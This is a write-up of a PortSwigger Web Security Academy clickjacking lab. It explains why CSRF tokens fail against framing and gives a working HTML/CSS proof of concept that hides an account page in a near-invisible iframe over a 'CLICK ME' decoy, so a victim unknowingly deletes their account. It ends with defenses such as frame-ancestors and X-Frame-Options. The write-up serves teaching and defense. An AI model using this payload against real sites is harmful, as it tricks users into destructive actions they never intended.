# Lab: Basic Clickjacking with CSRF Token Protection

**Platform:** PortSwigger Web Security Academy
**Category:** Clickjacking (UI Redressing)
**Level:** Apprentice
**Status:** Solved

## Problem

The application has login functionality and a **Delete account** button protected by a CSRF token. The account page can still be loaded inside an `<iframe>` on another site.

The goal is to frame the account page and trick the victim (using Chrome) into deleting their account by clicking on a decoy element.

Test credentials: `wiener:peter`

## Discovery / Exploitation

### Why the CSRF token does not help

A CSRF token stops an attacker's site from **forging** a request, because the attacker cannot read the token.

In clickjacking, nothing is forged. The victim's browser loads the **real** page inside the iframe, with the victim's session and a valid token. The victim clicks the real button, so the server receives a legitimate request.

### Building the attack

1. Log in as `wiener` and locate the **Delete account** button on `/my-account`.
2. On the exploit server, create a page with two layers: a visible decoy and an almost invisible iframe on top of it.
3. Raise the opacity temporarily (for example `0.1`) to see both layers, then adjust `top` and `left` until the decoy sits exactly under the button.
4. Lower the opacity so the iframe cannot be seen.
5. Store the exploit and deliver it to the victim.

Do not click the button while testing, because it deletes your own test account.

## Proof of Concept

```html
<style>
    iframe {
        position: relative;
        width: 1000px;
        height: 700px;
        opacity: 0.0000001;
        z-index: 2;
    }

    div {
        position: absolute;
        top: 515px;
        left: 60px;
        z-index: 1;
    }
</style>

<div>CLICK ME</div>

<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

| Property | Purpose |
|---|---|
| `opacity: 0.0000001` | Makes the framed page invisible while it stays clickable |
| `z-index: 2` (iframe) | Places the real page **above** the decoy, so it receives the click |
| `z-index: 1` (div) | Keeps the decoy underneath, visible through the iframe |
| `position: absolute`, `top`, `left` | Aligns **CLICK ME** with the **Delete account** button |
| `position: relative` (iframe) | Allows `z-index` to apply to the iframe |

**Result:** The victim saw only **CLICK ME**, clicked it, and actually pressed **Delete account**. The lab was solved.

**Note:** The pixel values depend on the page layout, window size and zoom level, so they may need adjusting.

## Remediation

1. **Block framing with CSP** (main defense):
   ```
   Content-Security-Policy: frame-ancestors 'none';
   ```
   Use `'self'` if the application needs to frame its own pages.

2. **Add `X-Frame-Options`** for older browsers:
   ```
   X-Frame-Options: DENY
   ```

3. **Set session cookies to `SameSite=Lax` or `Strict`**, so they are not sent when the page is framed by another site. This is defense in depth and does not stop framing from the same site.

4. **Require confirmation for destructive actions**, such as re-entering the password before deleting an account.

5. **Do not rely on JavaScript frame-busting scripts**, which can often be bypassed (for example with the iframe `sandbox` attribute).
